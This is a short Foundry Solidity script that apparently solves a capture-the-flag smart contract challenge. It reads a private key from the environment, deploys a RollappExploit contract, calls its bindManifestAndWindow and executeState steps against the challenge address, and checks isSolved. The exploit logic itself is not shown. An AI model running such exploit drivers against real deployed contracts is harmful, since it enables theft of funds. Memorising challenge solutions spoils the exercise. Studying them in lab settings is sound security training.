// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Script.sol";
import "forge-std/console.sol";
import {IChallenge, RollappExploit} from "../src/Solve.sol";

contract Solve is Script {
    function run() external {
        uint256 privateKey = vm.envUint("PRIVATE_KEY");
        address challengeAddr = vm.envAddress("CONTRACT_ADDRESS");
        address learner = vm.addr(privateKey);

        IChallenge challenge = IChallenge(challengeAddr);
        console.log("challenge", challengeAddr);
        console.log("player", learner);
        console.log("isSolved(before)", challenge.isSolved());

        vm.startBroadcast(privateKey);

        if (challenge.challenger() == address(0)) {
            challenge.register();
        }

        RollappExploit exploit = new RollappExploit();
        exploit.bindManifestAndWindow(challengeAddr, learner, true);
        for (uint256 i = 0; i < 5; ++i) {
            exploit.executeState(challengeAddr, learner, i, true);
        }
        bool solved = challenge.isSolved();

        vm.stopBroadcast();

        console.log("isSolved(after)", solved);
        require(solved, "exploit failed");
    }
}
